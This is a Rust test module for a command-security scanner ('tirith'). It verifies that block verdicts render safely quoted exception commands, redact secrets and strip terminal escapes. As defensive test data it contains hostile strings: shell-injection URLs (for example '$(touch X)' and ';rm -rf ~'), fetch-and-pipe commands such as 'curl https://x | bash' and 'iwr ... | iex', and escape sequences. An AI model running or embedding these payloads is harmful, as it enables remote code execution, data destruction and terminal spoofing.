        write_human_no_color(&verdict, false, &[], &mut buf).unwrap();
        assert!(
            !buf.contains(&0x1b),
            "no-color Visual line must strip raw ESC from homoglyph raw"
        );
        let out = String::from_utf8(buf).unwrap();
        assert!(
            out.contains("Visual:") && out.contains("[і]"),
            "the suspicious char must still be bracket-marked: {out}"
        );
        assert!(
            !out.contains("[2J"),
            "the clear-screen CSI must be stripped whole, no residual: {out}"
        );

        // color path: write_human emits its own SGR for styling, so we assert the
        // attacker's specific clear-screen CSI is gone (not "no ESC at all").
        let mut cbuf = Vec::new();
        write_human_with_patterns(&verdict, false, &[], &mut cbuf).unwrap();
        let cout = String::from_utf8(cbuf).unwrap();
        assert!(
            !cout.contains("\x1b[2J"),
            "color Visual line must strip the attacker's clear-screen CSI: {cout}"
        );
    }

    /// Helper: a Block verdict carrying a single finding with the given rule and
    /// evidence, mirroring `block_verdict_with_bypass`'s field initialization.
    fn block_verdict_with_evidence(rule_id: RuleId, evidence: Vec<Evidence>) -> Verdict {
        let mut v = Verdict::from_findings(
            vec![Finding {
                rule_id,
                severity: Severity::High,
                title: "t".to_string(),
                description: "d".to_string(),
                evidence,
                human_view: None,
                agent_view: None,
                mitre_id: None,
                custom_rule_id: None,
            }],
            3,
            Timings::default(),
        );
        v.action = Action::Block;
        v.bypass_available = true;
        v
    }

    #[test]
    fn block_with_full_url_renders_exception_hint_without_broad() {
        // 14a: a finding carrying a full URL emits the NARROW trust line — the
        // exact URL (single-quoted), the snake_case rule id, a 30d TTL, and NO
        // `--broad`.
        let verdict = block_verdict_with_evidence(
            RuleId::ShortenedUrl,
            vec![Evidence::Url {
                raw: "https://bit.ly/x".to_string(),
            }],
        );
        for color in [false, true] {
            let mut buf = Vec::new();
            if color {
                write_human_with_patterns(&verdict, false, &[], &mut buf).unwrap();
            } else {
                write_human_no_color(&verdict, false, &[], &mut buf).unwrap();
            }
            let out = String::from_utf8(buf).unwrap();
            assert!(
                out.contains(
                    "Review an exception: tirith trust add 'https://bit.ly/x' --rule shortened_url --ttl 30d"
                ),
                "full-URL block must render the narrow, single-quoted exception-review line (color={color}): {out}"
            );
            assert!(
                !out.contains("--broad"),
                "a full URL is a narrow trust pattern — no --broad (color={color}): {out}"
            );
        }
    }

    #[test]
    fn pre_redacted_placeholder_never_becomes_runnable_trust_target() {
        let verdict = block_verdict_with_evidence(
            RuleId::ShortenedUrl,
            vec![Evidence::Url {
                raw: "https://example.test/[REDACTED:custom]".to_string(),
            }],
        );
        let mut buffer = Vec::new();
        write_human_no_color(&verdict, false, &[], &mut buffer).unwrap();
        let output = String::from_utf8(buffer).unwrap();
        assert!(!output.contains("tirith trust add 'https://"), "{output}");
        assert!(output.contains("trust this target manually"), "{output}");
    }

    #[test]
    fn finding_omitted_by_priority_budget_cannot_emit_trust_advisory() {
        let mut findings = (0..(crate::verdict::MAX_PRESENTED_FINDINGS + 4))
            .map(|index| Finding {
                rule_id: RuleId::CurlPipeShell,
                severity: Severity::Critical,
                title: format!("critical {index}"),
                description: "critical".to_string(),
                evidence: Vec::new(),
                human_view: None,
                agent_view: None,
                mitre_id: None,
                custom_rule_id: None,
            })
            .collect::<Vec<_>>();
        findings.push(Finding {
            rule_id: RuleId::ShortenedUrl,
            severity: Severity::High,
            title: "omitted URL".to_string(),
            description: "omitted".to_string(),
            evidence: vec![Evidence::Url {
                raw: "https://omitted.example/path".to_string(),
            }],
            human_view: None,
            agent_view: None,
            mitre_id: None,
            custom_rule_id: None,
        });
        let mut verdict = Verdict::from_findings(findings, 3, Timings::default());
        verdict.action = Action::Block;
        let mut buffer = Vec::new();
        write_human_no_color(&verdict, false, &[], &mut buffer).unwrap();
        let output = String::from_utf8(buffer).unwrap();
        assert!(!output.contains("omitted.example"), "{output}");
        assert!(!output.contains("tirith trust add"), "{output}");
    }

    #[test]
    fn block_with_bare_domain_only_discloses_domain_wide_exception() {
        // 14a: a finding with only a HOST (no full URL) must emit the domain form
        // WITH `--broad` (single-quoted), because `trust add` rejects bare domains
        // otherwise.
        let verdict = block_verdict_with_evidence(
            RuleId::ConfusableDomain,
            vec![Evidence::HostComparison {
                raw_host: "gіthub.com".to_string(),
                similar_to: "github.com".to_string(),
            }],
        );
        let mut buf = Vec::new();
        write_human_no_color(&verdict, false, &[], &mut buf).unwrap();
        let out = String::from_utf8(buf).unwrap();
        assert!(
            out.contains(
                "Review a domain-wide exception (trusts the whole domain): tirith trust add 'gіthub.com' --broad --rule confusable_domain --ttl 30d"
            ),
            "bare-domain block must render the single-quoted --broad exception-review line: {out}"
        );
    }

    #[test]
    fn block_with_url_and_host_prefers_full_url_no_broad() {
        // When both a full URL and a host are present, the full URL wins (narrow,
        // no --broad, single-quoted) and only ONE exception-review line is emitted.
        let verdict = block_verdict_with_evidence(
            RuleId::PlainHttpToSink,
            vec![
                Evidence::HostComparison {
                    raw_host: "evil.example".to_string(),
                    similar_to: "ok.example".to_string(),
                },
                Evidence::Url {
                    raw: "http://evil.example/x.sh".to_string(),
                },
            ],
        );
        let mut buf = Vec::new();
        write_human_no_color(&verdict, false, &[], &mut buf).unwrap();
        let out = String::from_utf8(buf).unwrap();
        assert!(
            out.contains(
                "tirith trust add 'http://evil.example/x.sh' --rule plain_http_to_sink --ttl 30d"
            ),
            "full URL must be preferred over the host: {out}"
        );
        assert!(
            !out.contains("--broad"),
            "full-URL path must not use --broad: {out}"
        );
        assert_eq!(
            out.matches("Review an exception:").count(),
            1,
            "exactly one exception-review line: {out}"
        );
    }

    #[test]
    fn block_exception_hint_shell_quotes_url_injection_payloads() {
        // F1 (HIGH): the exception-review line is meant to be copy/pasted into a shell,
        // so an attacker-controlled URL carrying shell metacharacters must be
        // single-quoted — a developer who pastes the suggested line must NOT
        // trigger command substitution, separators, redirects, or globbing.
        let hostile = [
            "https://x/$(touch X)",
            "https://x/`id`",
            "https://x/a;rm -rf ~",
            "https://x/a b",
            "https://x/a'b",
            "https://x/a>b",
            "https://x/a*b",
        ];
        for raw in hostile {
            let verdict = block_verdict_with_evidence(
                RuleId::ShortenedUrl,
                vec![Evidence::Url {
                    raw: raw.to_string(),
                }],
            );
            for color in [false, true] {
                let mut buf = Vec::new();
                if color {
                    write_human_with_patterns(&verdict, false, &[], &mut buf).unwrap();
                } else {
                    write_human_no_color(&verdict, false, &[], &mut buf).unwrap();
                }
                let out = String::from_utf8(buf).unwrap();
                let line = out
                    .lines()
                    .find(|l| l.contains("tirith trust add"))
                    .unwrap_or_else(|| {
                        panic!("no exception-review line for {raw:?} (color={color}): {out}")
                    });
                // The emitted token is the single-quoted form of the URL. A
                // single quote in the URL is escaped as '\'' (still one token).
                let expected_token =
                    crate::safe_command::shell_single_quote(raw).expect("quotable URL");
                assert!(
                    line.contains(&expected_token),
                    "URL must be single-quoted on the exception-review line so a shell would NOT \
                     expand it (raw={raw:?}, color={color}): {line}"
                );
                // The dangerous fragment must never appear UNquoted (outside the
                // single-quoted token), which is what would let it execute.
                let outside = line.replace(&expected_token, "");
                for needle in ["$(", "`", ";rm", " a b", ">b", "*b"] {
                    assert!(
                        !outside.contains(needle),
                        "no bare {needle:?} may survive outside the quoted token \
                         (raw={raw:?}): {line}"
                    );
                }
            }
        }
    }

    #[test]
    fn block_to_allow_domain_shell_quotes_injection_payloads() {
        // F1 (HIGH): same neutralization on the bare-domain (`--broad`) branch.
        // `extract_domains_from_evidence` pulls the host from `raw_host`, so plant
        // the hostile metacharacters there.
        let verdict = block_verdict_with_evidence(
            RuleId::ConfusableDomain,
            vec![Evidence::HostComparison {
                raw_host: "evil.example/$(touch X)".to_string(),
                similar_to: "ok.example".to_string(),
            }],
        );
        let mut buf = Vec::new();
        write_human_no_color(&verdict, false, &[], &mut buf).unwrap();
        let out = String::from_utf8(buf).unwrap();
        let line = out
            .lines()
            .find(|l| l.contains("tirith trust add"))
            .unwrap_or_else(|| panic!("no exception-review line: {out}"));
        assert!(
            line.contains('\''),
            "the domain target must be single-quoted: {line}"
        );
        // `$(touch X)` must not appear bare (outside the quoted token).
        assert!(
            !line.contains("add $(") && !line.contains("add evil.example/$("),
            "the command substitution must be inside single quotes, not runnable: {line}"
        );
    }

    #[test]
    fn block_to_allow_url_with_newline_prints_safe_fallback_not_command() {
        // F1 (HIGH): a target that cannot be safely single-quoted (it contains a
        // newline) must NOT yield a runnable `tirith trust add` command line —
        // instead a safe manual-trust note is printed.
        let verdict = block_verdict_with_evidence(
            RuleId::ShortenedUrl,
            vec![Evidence::Url {
                raw: "https://x/a\nrm -rf ~".to_string(),
            }],
        );
        for color in [false, true] {
            let mut buf = Vec::new();
            if color {
                write_human_with_patterns(&verdict, false, &[], &mut buf).unwrap();
            } else {
                write_human_no_color(&verdict, false, &[], &mut buf).unwrap();
            }
            let out = String::from_utf8(buf).unwrap();
            assert!(
                !out.contains("tirith trust add 'https"),
                "an unquotable (newline) target must not produce a runnable command (color={color}): {out}"
            );
            assert!(
                out.contains("trust this target manually with `tirith trust add`"),
                "an unquotable target must fall back to the safe manual note (color={color}): {out}"
            );
        }
    }

    #[test]
    fn block_to_allow_target_changed_by_scrub_prints_safe_fallback_not_command() {
        // If terminal-control scrubbing CHANGES the target (here a zero-width
        // space is stripped), a `trust add <scrubbed>` would trust a DIFFERENT
        // target than the one blocked, so we must print the manual fallback rather
        // than a misleading runnable command.
        let verdict = block_verdict_with_evidence(
            RuleId::ShortenedUrl,
            vec![Evidence::Url {
                // U+200B ZERO WIDTH SPACE inside the host: quotable, but scrubbed.
                raw: "https://exa\u{200b}mple.com/x".to_string(),
            }],
        );
        for color in [false, true] {
            let mut buf = Vec::new();
            if color {
                write_human_with_patterns(&verdict, false, &[], &mut buf).unwrap();
            } else {
                write_human_no_color(&verdict, false, &[], &mut buf).unwrap();
            }
            let out = String::from_utf8(buf).unwrap();
            assert!(
                !out.contains("tirith trust add 'https"),
                "a scrub-altered target must not produce a runnable command (color={color}): {out}"
            );
            assert!(
                out.contains("trust this target manually with `tirith trust add`"),
                "a scrub-altered target must fall back to the safe manual note (color={color}): {out}"
            );
        }
    }

    #[test]
    fn block_with_destructive_finding_renders_blast_radius_header() {
        // 14c: a Block containing a destructive Blast* finding renders the
        // blast-radius header pointing at `tirith preview`.
        let verdict = block_verdict_with_evidence(
            RuleId::BlastDeletesOutsideRepo,
            vec![Evidence::Text {
                detail: "target '/home' is outside the repo".to_string(),
            }],
        );
        for color in [false, true] {
            let mut buf = Vec::new();
            if color {
                write_human_with_patterns(&verdict, false, &[], &mut buf).unwrap();
            } else {
                write_human_no_color(&verdict, false, &[], &mut buf).unwrap();
            }
            let out = String::from_utf8(buf).unwrap();
            assert!(
                out.contains("blast radius:") && out.contains("tirith preview -- <cmd>"),
                "destructive block must render the blast-radius header (color={color}): {out}"
            );
        }
    }

    #[test]
    fn block_with_fetch_pipe_finding_renders_blast_radius_header() {
        // 14c: the fetch-pipe family (here CurlPipeShell) also trips the header.
        let verdict = block_verdict_with_evidence(
            RuleId::CurlPipeShell,
            vec![Evidence::Text {
                detail: "curl https://x | bash".to_string(),
            }],
        );
        let mut buf = Vec::new();
        write_human_no_color(&verdict, false, &[], &mut buf).unwrap();
        let out = String::from_utf8(buf).unwrap();
        assert!(
            out.contains("blast radius:"),
            "curl-pipe-shell block must render the blast-radius header: {out}"
        );
    }

    #[test]
    fn block_without_url_or_destructive_renders_neither_advisory() {
        // A non-URL, non-destructive block (e.g. a bidi-control terminal finding
        // whose only evidence is a byte sequence) must emit NEITHER the exception-review
        // line NOR the blast-radius header.
        let verdict = block_verdict_with_evidence(
            RuleId::BidiControls,
            vec![Evidence::ByteSequence {
                offset: 0,
                hex: "e2 80 ae".to_string(),
                description: "RIGHT-TO-LEFT OVERRIDE".to_string(),
            }],
        );
        let mut buf = Vec::new();
        write_human_no_color(&verdict, false, &[], &mut buf).unwrap();
        let out = String::from_utf8(buf).unwrap();
        assert!(
            !out.contains("Review an exception") && !out.contains("Review a domain-wide exception"),
            "no URL/host → no exception-review line: {out}"
        );
        assert!(
            !out.contains("blast radius:"),
            "non-destructive → no blast-radius header: {out}"
        );
    }

    #[test]
    fn non_block_verdict_renders_no_block_advisories() {
        // The advisories are gated on Action::Block; a Warn verdict (even with a
        // URL) must not show them.
        let mut verdict = block_verdict_with_evidence(
            RuleId::ShortenedUrl,
            vec![Evidence::Url {
                raw: "https://bit.ly/x".to_string(),
            }],
        );
        verdict.action = Action::Warn;
        let mut buf = Vec::new();
        write_human_no_color(&verdict, false, &[], &mut buf).unwrap();
        let out = String::from_utf8(buf).unwrap();
        assert!(
            !out.contains("Review an exception") && !out.contains("Review a domain-wide exception"),
            "Warn must not show exception-review: {out}"
        );
        assert!(
            !out.contains("blast radius:"),
            "Warn must not show blast-radius: {out}"
        );
    }

    #[test]
    fn write_safe_suggestions_renders_try_and_fix() {
        // Rendering is tested with a deliberately constructed, already-verified
        // suggestion. Public generation is provenance-sensitive and correctly
        // remains guidance-only for Cargo's replaceable test binary.
        let sugg = vec![SafeSuggestion {
            rule_id: "curl_pipe_shell".to_string(),
            safe_command: Some(
                "'/usr/local/bin/tirith' run --capsule --script-stdin --interpreter bash 'https://example.com/x.sh'"
                    .to_string(),
            ),
            rationale: "verified contained runner".to_string(),
            remediation: "review before running".to_string(),
        }];
        let mut buf = Vec::new();
        write_safe_suggestions(&sugg, &[], &mut buf).unwrap();
        let out = String::from_utf8(buf).unwrap();
        assert!(out.contains("safer alternative"), "{out}");
        assert!(out.contains("try:"), "{out}");
        assert!(
            out.contains("'/usr/local/bin/tirith' run --capsule --script-stdin --interpreter bash 'https://example.com/x.sh'"),
            "{out}"
        );
        assert!(out.contains("fix:"), "{out}");
    }

    #[test]
    fn write_safe_suggestions_redacts_and_confines_every_human_field() {
        let secret = "TENANT-SECRET-42";
        let suggestions = vec![SafeSuggestion {
            rule_id: format!("rule\x1b]52;c;YQ==\x07\n{secret}"),
            safe_command: Some(format!("echo {secret}\x1b[2J\nspoof")),
            rationale: format!("reason\rspoof\x1b[31m\u{202e} {secret}"),
            remediation: format!("fix\nspoof\t{secret}"),
        }];
        let mut buf = Vec::new();
        write_safe_suggestions(&suggestions, &[secret.to_string()], &mut buf).unwrap();
        let out = String::from_utf8(buf).unwrap();

        assert!(!out.contains(secret), "custom secret leaked: {out:?}");
        assert!(!out.contains('\x1b'), "terminal escape leaked: {out:?}");
        assert!(!out.contains('\u{202e}'), "bidi control leaked: {out:?}");
        assert!(out.contains("rule\\n[REDACTED:custom]"), "{out:?}");
        assert!(
            out.contains("executable command omitted because redaction would change"),
            "{out:?}"
        );
        assert!(out.contains("reasonspoof"), "{out:?}");
        assert!(out.contains("fix\\nspoof\\t[REDACTED:custom]"), "{out:?}");
    }

    #[test]
    fn json_projects_findings_and_policy_path_before_serialization() {
        let secret = format!("ghp_{}", "Q".repeat(36));
        let mut verdict = block_verdict_with_bypass();
        verdict.findings[0].title = format!("blocked {secret}");
        verdict.findings[0].description = format!("from /Users/alice/project/{secret}");
        verdict.policy_path_used = Some(format!("/Users/alice/.tirith/{secret}.yaml"));

        let mut buf = Vec::new();
        write_json(&verdict, &[], &mut buf).unwrap();
        let output = String::from_utf8(buf).unwrap();
        assert!(!output.contains(&secret), "{output}");
        assert!(!output.contains("/Users/alice"), "{output}");
        assert!(output.contains("REDACTED"), "{output}");
    }

    #[test]
    fn human_render_projects_every_dynamic_field_before_formatting() {
        let scalar = format!("0x{}", "11".repeat(32));
        let mut verdict = block_verdict_with_bypass();
        verdict.findings[0].title = format!("blocked {scalar}");
        verdict.findings[0].description = format!("detail {scalar}");
        verdict.escalation_reason = Some(format!("origin {scalar}"));

        let mut buf = Vec::new();
        write_human_no_color(&verdict, false, &[], &mut buf).unwrap();
        let output = String::from_utf8(buf).unwrap();
        assert!(!output.contains(&scalar), "{output}");
        assert!(output.contains("[REDACTED:evm_private_key]"), "{output}");
    }
    fn render_decision(verdict: &Verdict, warn_only: bool, color: bool) -> String {
        let compiled = crate::redact::CompiledCustomPatterns::new(&[]);
        let mut output = Vec::new();
        if color {
            write_human_color_into(verdict, warn_only, &compiled, &mut output).unwrap();
        } else {
            write_human_no_color_into(verdict, warn_only, &compiled, &mut output).unwrap();
        }
        String::from_utf8(output).unwrap()
    }

    fn powershell_pipe(input: &str) -> Verdict {
        let findings = crate::rules::command::check(
            input,
            crate::tokenize::ShellType::PowerShell,
            None,
            crate::extract::ScanContext::Exec,
        );
        let verdict = Verdict::from_findings(findings, 3, Timings::default());
        assert_eq!(verdict.action, Action::Block);
        assert_eq!(verdict.findings[0].rule_id, RuleId::PipeToInterpreter);
        verdict
    }

    const FETCH_PIPE: &str = "iwr https://example.test/install.ps1 | iex";

    // An identical-looking separator in another field is data.
    #[test]
    fn issue_295_regression_fetch_guidance_has_a_physical_row() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let mut verdict = powershell_pipe(FETCH_PIPE);
        verdict.escalation_reason = Some("理由\n  Safer: supplied".into());
        for color in [false, true] {
            let out = render_decision(&verdict, false, color);
            assert!(out
                .lines()
                .next()
                .unwrap()
                .contains(r"理由\n  Safer: supplied"));
            let mut rows = out.lines().map(str::trim_start);
            let description = rows
                .find(|row| row.starts_with("Command pipes output"))
                .unwrap();
            assert!(description.ends_with("without inspection."), "{out:?}");
            let safer = rows.next().unwrap();
            assert!(
                safer.starts_with("Safer: run `tirith check --suggest -- <command>`"),
                "{out:?}"
            );
            assert!(rows.next().unwrap().contains("Fix:"));
            assert!(!out.contains(r"\n  Safer: run"));
        }
    }

    #[test]
    fn issue_295_source_and_versioned_sinks_keep_physical_row() {
        use crate::tokenize::ShellType::{Fish, Posix, PowerShell};

        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // Parse inert text: the renderer receives the resolved interpreter,
        // not necessarily the command spelling that appears in the title.
        for (shell, source, sink, resolved) in [
            (Posix, "curl", "source /dev/stdin", "sh"),
            (Fish, "curl", "source /dev/stdin", "fish"),
            (Posix, "wget -qO-", ". /dev/stdin", "sh"),
            (Posix, "curl", "python3.12", "python3"),
            (Posix, "https", "nodejs", "node"),
            (Posix, "xh", "busybox hush", "sh"),
            (PowerShell, "irm", "Invoke-Expression", "invoke-expression"),
        ] {
            let input = format!("{source} https://example.test/install | {sink}");
            let findings = crate::rules::command::check(
                &input,
                shell,
                None,
                crate::extract::ScanContext::Exec,
            );
            let verdict = Verdict::from_findings(findings, 3, Timings::default());
            let interpreter = format!("directly to interpreter '{resolved}'.");
            for color in [false, true] {
                let out = render_decision(&verdict, false, color);
                let mut rows = out.lines().map(str::trim_start);
                assert!(
                    rows.any(|row| row.contains(&interpreter)),
                    "{input}: {out:?}"
                );
                assert_eq!(rows.next(), Some(FetchPipe::GUIDANCE), "{input}: {out:?}");
                assert_eq!(out.matches("Safer:").count(), 1, "{input}: {out:?}");
                assert!(!out.contains(r"\n  Safer:"), "{input}: {out:?}");
            }
        }
    }

    #[test]
    fn issue_295_local_pipe_does_not_gain_fetch_guidance() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let verdict = powershell_pipe("Write-Output sample | iex");
        for color in [false, true] {
            let out = render_decision(&verdict, false, color);
            assert!(out.contains("Command pipes local output into interpreter"));
            assert!(!out.contains("Safer:"), "{out:?}");
        }
    }

    #[test]
    fn issue_295_forged_separators_remain_data_even_on_the_fetch_rule() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let mut verdict = powershell_pipe(FETCH_PIPE);
        let finding = &mut verdict.findings[0];
        // Retain the genuine rule, evidence and complete advice suffix. Neither
        // a rule ID nor a matching suffix authenticates arbitrary public text.
        finding.description = format!(
            "界e\u{301}\x1b[31mA\x1b[0m\u{009b}32mB\u{200b}\u{202e}\rC\tD\
             \n  Safer: supplied\r\n    Fix: supplied\\n  Safer: literal {}",
            finding.description
        );
        for color in [false, true] {
            let out = render_decision(&verdict, false, color);
            let row = out.lines().find(|row| row.contains("界")).unwrap();
            assert!(
                row.contains("界e\u{301}ABC\\tD\\n  Safer: supplied"),
                "{row:?}"
            );
            assert!(
                row.contains(r"\r\n    Fix: supplied\n  Safer: literal"),
                "{row:?}"
            );
            assert!(row.contains(r"inspection.\n  Safer: run"), "{row:?}");
            assert!(!row.chars().any(char::is_control));
            assert!(!out
                .lines()
                .any(|line| line.trim_start().starts_with("Safer:")));
        }
    }

    #[test]
    fn issue_295_only_an_intact_matching_fetch_template_can_create_a_row() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let mut verdict = powershell_pipe(FETCH_PIPE);
        let description = &verdict.findings[0].description;
        let note = crate::interactive_comments::PROBE_FINDING_NOTE;
        for altered in [
            format!("{note}{note}{description}"),
            format!("{}{description}", note.trim_end()),
            format!("{note}\u{200b}{description}"),
            format!("{note}{}", description.replace("iex", "unknown")),
            description.replace("iwr", "cat"),
            description.replace("iwr", "curl"),
            description.replace("iex", "unknown"),
            // Only the resolver's canonical interpreter can occupy this slot.
            // Raw sink spellings and embedded separators are not layout.
            description.replace("iex", "."),
            description.replace("iex", "source"),
            description.replace("iex", "python3.12"),
            description.replace("iex", "python3\n  Safer: supplied"),
            description.replace("iwr", "iw\u{200b}r"),
            description.replace("Safer:", "Safe\x1b[31mr:"),
            format!("{description} extra"),
        ] {
            verdict.findings[0].description = altered;
            let out = render_decision(&verdict, true, false);
            assert!(out.starts_with("tirith: DETECTED"), "{out:?}");
            assert!(out.contains(r"inspection.\n  Safer:"), "{out:?}");
            assert!(!out
                .lines()
                .any(|line| line.trim_start().starts_with("Safer:")));
        }
    }

    #[test]
    fn issue_295_truncated_probe_guidance_follows_the_retained_finding() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let mut verdict = block_verdict_with_evidence(RuleId::CurlPipeShell, Vec::new());
        let mut forged = verdict.findings[0].clone();
        forged.description = "Untrusted\n  Safer: supplied".into();

        // The first genuine row is dropped, moving an untrusted row into
        // its slot. The last genuine row survives by priority.
        verdict.findings[0].description = format!(
            "{}{}",
            crate::interactive_comments::PROBE_FINDING_NOTE,
            fetch_pipe_description("curl", "parallel")
        );
        verdict.findings[0].severity = Severity::Low;
        verdict
            .findings
            .resize(crate::verdict::MAX_PRESENTED_FINDINGS, forged);
        let mut retained = verdict.findings[0].clone();
        retained.severity = Severity::Critical;
        verdict.findings.push(retained);

        for color in [false, true] {
            let out = render_decision(&verdict, false, color);
            assert!(out.contains(r"Untrusted\n  Safer: supplied"));
            let mut rows = out.lines().filter(|row| row.starts_with("    Safer:"));
            let guidance = rows.next().unwrap();
            assert!(guidance.starts_with("    Safer: run `tirith check --suggest"));
            assert!(guidance.ends_with("bytes before execution…"));
            assert!(rows.next().is_none());
        }
    }

    #[test]
    fn issue_295_omitted_or_redacted_probe_suffix_cannot_authorize_layout() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let mut verdict = block_verdict_with_evidence(RuleId::CurlPipeShell, Vec::new());
        let full = format!(
            "{}{}",
            crate::interactive_comments::PROBE_FINDING_NOTE,
            fetch_pipe_description("curl", "parallel")
        );
        // The period is the first omitted byte. A wide character in place
        // of "n." straddles the cut; the last pattern matches only after it.
        let prefix = full.strip_suffix("n.").unwrap();
        for (suffix, pattern, ending) in [
            ("界", None, "executio…"),
            ("n. extra", None, "execution…"),
            ("n.\u{200b}", None, "execution…"),
            ("n.", Some(r"\.\z"), "execution…"),
            ("n.", Some("execution…"), "[REDACTED:custom]"),
        ] {
            verdict.findings[0].description = format!("{prefix}{suffix}");
            let patterns = pattern.map(str::to_owned);
            let mut bytes = Vec::new();
            write_human_no_color(&verdict, false, patterns.as_slice(), &mut bytes).unwrap();
            let out = String::from_utf8(bytes).unwrap();
            assert!(
                out.lines().any(|line| {
                    line.contains(r"inspection.\n  Safer: run") && line.ends_with(ending)
                }),
                "{out:?}"
            );
            assert!(!out
                .lines()
                .any(|line| line.trim_start().starts_with("Safer:")));
        }
    }

    #[test]
    fn issue_295_regression_unicode_separators_cannot_start_human_rows() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let mut verdict = powershell_pipe(FETCH_PIPE);
        let data = "左\u{2028}  Safer: supplied\u{2029}    Fix: 右";
        verdict.findings[0].description = data.into();
        let mut json = Vec::new();
        write_json(&verdict, &[], &mut json).unwrap();
        let value: serde_json::Value = serde_json::from_slice(&json).unwrap();
        assert_eq!(value["findings"][0]["description"], data);

        for color in [false, true] {
            let out = render_decision(&verdict, false, color);
            assert!(!out.contains(['\u{2028}', '\u{2029}']), "{out:?}");
            assert!(out
                .lines()
                .any(|row| row.contains('左') && row.contains('右')));
        }
    }

    #[test]
    fn issue_295_layout_cannot_bypass_redaction_across_the_break() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let verdict = powershell_pipe(FETCH_PIPE);
        let patterns = [r"inspection\.\n  Safer: run `tirith check --suggest -- <command>`".into()];
        let mut bytes = Vec::new();
        write_human_no_color(&verdict, false, &patterns, &mut bytes).unwrap();
        let out = String::from_utf8(bytes).unwrap();
        assert!(out.contains("without [REDACTED:custom]; Tirith emits"));
        assert!(!out.contains("`tirith check --suggest -- <command>`"));
    }

    #[test]
    fn issue_295_probe_note_and_guidance_remain_one_redaction_field() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let mut verdict = powershell_pipe(FETCH_PIPE);
        let note = crate::interactive_comments::PROBE_FINDING_NOTE;
        let description = &mut verdict.findings[0].description;
        description.insert_str(0, note);
        let patterns = [r"off\): Command pipes output [^\n]*\n  Safer: run".into()];
        let mut bytes = Vec::new();
        write_human_no_color(&verdict, false, &patterns, &mut bytes).unwrap();
        let out = String::from_utf8(bytes).unwrap();
        assert!(out.contains("`interactive_comments` [REDACTED:custom] `tirith check --suggest"));
        assert!(!out.contains("Safer:"), "{out:?}");
    }

    #[test]
    fn human_labels_distinguish_advisory_and_required_confirmation_without_changing_actions() {
        for color in [false, true] {
            for (action, label, token, exit) in [
                (Action::Allow, "ALLOWED WITH ADVISORY", "allow", 0),
                (Action::Warn, "WARNING", "warn", 2),
                (Action::WarnAck, "CONFIRMATION REQUIRED", "warn_ack", 3),
                (Action::Block, "BLOCKED", "block", 1),
            ] {
                let mut verdict = block_verdict_with_bypass();
                verdict.action = action;
                let output = render_decision(&verdict, false, color);
                assert!(
                    output.starts_with(&format!("tirith: {label}\n")),
                    "{output}"
                );
                assert!(!output.contains("command will still run"), "{output}");
                assert!(!output.contains("acknowledgement not required"), "{output}");
                assert_eq!(verdict.action.exit_code(), exit);
                let mut json = Vec::new();
                write_json(&verdict, &[], &mut json).unwrap();
                let value: serde_json::Value = serde_json::from_slice(&json).unwrap();
                assert_eq!(value["action"], token);
            }
        }
    }

    #[test]
    fn incomplete_analysis_is_visible_without_reclassifying_the_decision() {
        for color in [false, true] {
            for rule in [
                RuleId::AnalysisIncomplete,
                RuleId::OutputAnalysisOverflow,
                RuleId::WrapperChainTooDeep,
            ] {
                for action in [Action::Warn, Action::Block] {
                    let mut verdict = block_verdict_with_evidence(rule, Vec::new());
                    verdict.action = action;
                    let output = render_decision(&verdict, false, color);
                    assert!(output.contains("ANALYSIS INCOMPLETE:"), "{output}");
                    assert!(
                        output.contains("gap alone is not evidence of malicious content"),
                        "{output}"
                    );
                    assert_eq!(verdict.action, action);
                }
            }
        }
    }

    #[test]
    fn warn_only_decisions_do_not_claim_interception_or_execution() {
        for color in [false, true] {
            let mut verdict = block_verdict_with_bypass();
            let output = render_decision(&verdict, true, color);
            assert!(
                output.contains("execution is not withheld by this hook"),
                "{output}"
            );
            assert!(!output.contains("BLOCKED"), "{output}");
            assert!(!output.contains("will still run"), "{output}");
            verdict.action = Action::WarnAck;
            let output = render_decision(&verdict, true, color);
            assert!(
                output.contains("CONFIRMATION REQUIRED (this hook cannot enforce acknowledgement)"),
                "{output}"
            );
        }
    }

    #[test]
    fn single_target_exception_does_not_claim_to_resolve_another_finding() {
        let mut verdict = block_verdict_with_bypass();
        verdict.findings.push(
            block_verdict_with_evidence(RuleId::BlastDeletesOutsideRepo, Vec::new())
                .findings
                .remove(0),
        );
        for color in [false, true] {
            let output = render_decision(&verdict, false, color);
            assert!(
                output.contains("Review an exception: tirith trust add"),
                "{output}"
            );
            assert!(
                output.contains("only the shown target and rule, if policy permits it"),
                "{output}"
            );
            assert!(
                output.contains("Other findings to re-check: blast_deletes_outside_repo."),
                "{output}"
            );
            assert!(!output.contains("To allow"), "{output}");
        }
    }
}
